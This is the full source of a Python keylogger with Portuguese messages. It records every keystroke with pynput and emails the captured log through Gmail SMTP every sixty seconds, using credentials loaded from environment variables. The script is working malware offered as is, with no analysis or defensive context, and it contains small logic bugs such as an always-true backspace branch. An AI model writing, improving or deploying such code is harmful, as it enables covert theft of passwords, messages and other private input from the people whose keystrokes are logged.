import os
import smtplib
from email.mime.text import MIMEText
from threading import Timer

from dotenv import dotenv_values, load_dotenv
from pynput import keyboard

load_dotenv()

recipient_email = os.getenv("MAIL_APPLICATION")
destination_email = os.getenv("MAIL_APPLICATION")
email_password = os.getenv("MAIL_PASSWORD")

log = ""


def send_email():
    global log
    if log:
        msg = MIMEText(log)
        msg["SUBJECT"] = "Dados capturados pelo keylogger"
        msg["From"] = recipient_email
        msg["To"] = destination_email
    try:
        server = smtplib.SMTP("smtp.gmail.com", 587)
        server.starttls()
        server.login(recipient_email, email_password)
        server.send_message(msg)

    except Exception as e:
        print("Erro ao enviar", e)

    log = ""

    Timer(60, send_email).start()


def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif keyboard.Key.backspace:
            log += "[<]"
        else:
            pass


with keyboard.Listener(on_press=on_press) as listener:
    send_email()
    listener.join()
